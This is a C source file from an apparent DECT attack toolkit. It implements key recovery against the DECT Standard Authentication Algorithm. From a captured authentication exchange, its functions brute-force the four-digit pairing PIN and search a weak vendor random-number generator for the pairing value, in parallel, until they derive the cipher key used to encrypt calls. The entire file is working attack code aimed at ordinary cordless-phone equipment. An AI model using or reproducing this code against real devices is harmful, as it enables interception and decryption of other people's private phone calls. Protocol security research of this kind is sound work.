#include "dsaa_attack.h"
#include "dsc_solver.h"
#include <stdio.h>
#include <string.h>
#ifdef _OPENMP
#include <omp.h>
#endif

/* Expand an arbitrary-length PIN/AC (1..16 bytes) into 128-bit K per ETSI EN 300 175-7 */
static void ac_to_k(const uint8_t *ac, size_t ac_len, uint8_t k[16]) {
    memset(k, 0, 16);
    if (!ac || ac_len == 0) return;
    if (ac_len > 16) ac_len = 16;
    for (size_t i = 0; i < 16; i++) {
        k[i] = ac[i % ac_len];
    }
}

bool dsaa_verify_ac_candidate(const uint8_t ac[16],
                              size_t ac_len,
                              const uint8_t rs_pairing[8],
                              const dsaa_auth_capture_t *auth,
                              uint8_t dck_out[DSC_KEY_BYTES],
                              uint8_t ck_out[DSC_KEY_BYTES]) {
    if (!ac || !rs_pairing || !auth) return false;

    uint8_t k_pin[16];
    ac_to_k(ac, ac_len, k_pin);

    /* Step 1: A21(K_pin, RS_pairing) -> UAK (128-bit, every 2nd bit inverted: XOR 0xAA) */
    uint8_t uak[16];
    dsaa_calc(k_pin, rs_pairing, uak);
    for (int i = 0; i < 16; i++) uak[i] ^= 0xAAu;

    /* Step 2: A11(UAK, RS_auth) -> KS (128-bit) */
    uint8_t ks[16];
    dsaa_calc(uak, auth->rs, ks);

    /* Step 3: A12(KS, RAND_F) -> DCK (bytes 4..11) + RES1 (bytes 12..15) */
    uint8_t a12_out[16];
    dsaa_calc(ks, auth->rand_f, a12_out);

    if (memcmp(a12_out + 12, auth->res1, 4) != 0) {
        return false;
    }

    if (dck_out) memcpy(dck_out, a12_out + 4, DSC_KEY_BYTES);
    if (ck_out)  dsc_dck_to_ck(a12_out + 4, ck_out);
    return true;
}

bool dsaa_search_4digit_pin(const uint8_t rs_pairing[8],
                            const dsaa_auth_capture_t *auth,
                            char pin_out[5],
                            uint8_t ck_out[DSC_KEY_BYTES]) {
    if (!rs_pairing || !auth) return false;
    uint8_t ac[16];
    memset(ac, 0, sizeof(ac));

    for (int pin = 0; pin < 10000; pin++) {
        char buf[8];
        snprintf(buf, sizeof(buf), "%04d", pin);
        memcpy(ac, buf, 4);
        if (dsaa_verify_ac_candidate(ac, 4, rs_pairing, auth, NULL, ck_out)) {
            if (pin_out) memcpy(pin_out, buf, 5);
            return true;
        }
    }
    return false;
}

void dsaa_vendor_a_prng(uint8_t xorval, uint16_t counter, uint8_t out[8]) {
    for (int i = 0; i < 8; i++) {
        out[i] = (uint8_t)(((counter >> i) & 0xFFu) ^ xorval);
    }
}

bool dsaa_is_vendor_a_prng_output(const uint8_t val[8],
                                  uint8_t *xorval_out,
                                  uint16_t *counter_out) {
    if (!val) return false;
    for (uint32_t xv = 0; xv < 256u; xv++) {
        uint8_t b0 = (uint8_t)(val[0] ^ xv);
        uint8_t b7 = (uint8_t)(val[7] ^ xv);
        uint16_t cnt = (uint16_t)b0 | (uint16_t)((b7 & 0xFEu) << 7);
        uint8_t test[8];
        dsaa_vendor_a_prng((uint8_t)xv, cnt, test);
        if (memcmp(test, val, 8) == 0) {
            if (xorval_out)  *xorval_out  = (uint8_t)xv;
            if (counter_out) *counter_out = cnt;
            return true;
        }
    }
    return false;
}

bool dsaa_search_vendor_a_prng(const uint8_t *ac,
                               size_t ac_len,
                               const dsaa_auth_capture_t *auth,
                               uint8_t ck_out[DSC_KEY_BYTES],
                               uint8_t *xorval_out,
                               uint16_t *counter_out) {
    if (!ac || ac_len == 0 || !auth || !ck_out) return false;
    uint8_t ac_pad[16];
    memset(ac_pad, 0, sizeof(ac_pad));
    size_t copy_len = (ac_len > 16) ? 16 : ac_len;
    memcpy(ac_pad, ac, copy_len);

    volatile int found = 0;
    uint8_t  res_ck[DSC_KEY_BYTES] = {0};
    uint8_t  res_xv = 0;
    uint16_t res_cnt = 0;

    #pragma omp parallel for schedule(dynamic, 1)
    for (int xv = 0; xv < 256; xv++) {
        int lf = 0;
        #pragma omp atomic read
        lf = found;
        if (lf || dsc_solver_is_cancelled()) continue;

        for (uint32_t cnt = 0; cnt < 65536u; cnt++) {
            if ((cnt & 0x3FFu) == 0u) {
                #pragma omp atomic read
                lf = found;
                if (lf || dsc_solver_is_cancelled()) break;
            }
            uint8_t rs_pair[8];
            uint8_t cand_ck[DSC_KEY_BYTES];
            dsaa_vendor_a_prng((uint8_t)xv, (uint16_t)cnt, rs_pair);
            if (dsaa_verify_ac_candidate(ac_pad, copy_len, rs_pair, auth, NULL, cand_ck)) {
                #pragma omp critical
                {
                    if (!found) {
                        memcpy(res_ck, cand_ck, DSC_KEY_BYTES);
                        res_xv  = (uint8_t)xv;
                        res_cnt = (uint16_t)cnt;
                        found   = 1;
                    }
                }
                break;
            }
        }
    }

    if (found) {
        memcpy(ck_out, res_ck, DSC_KEY_BYTES);
        if (xorval_out)  *xorval_out  = res_xv;
        if (counter_out) *counter_out = res_cnt;
        return true;
    }
    return false;
}

bool dsaa_search_combo_pin_prng(const dsaa_auth_capture_t *auth,
                                int pin_min,
                                int pin_max,
                                char pin_out[5],
                                uint8_t ck_out[DSC_KEY_BYTES],
                                uint8_t *xorval_out,
                                uint16_t *counter_out) {
    if (!auth || !ck_out) return false;
    if (pin_min < 0) pin_min = 0;
    if (pin_max > 9999) pin_max = 9999;
    if (pin_min > pin_max) return false;

    for (int pin = pin_min; pin <= pin_max; pin++) {
        if (dsc_solver_is_cancelled()) return false;
        char buf[8];
        snprintf(buf, sizeof(buf), "%04d", pin);
        uint8_t xv = 0;
        uint16_t cnt = 0;
        if (dsaa_search_vendor_a_prng((const uint8_t *)buf, 4, auth, ck_out, &xv, &cnt)) {
            if (pin_out) memcpy(pin_out, buf, 5);
            if (xorval_out)  *xorval_out  = xv;
            if (counter_out) *counter_out = cnt;
            return true;
        }
    }
    return false;
}
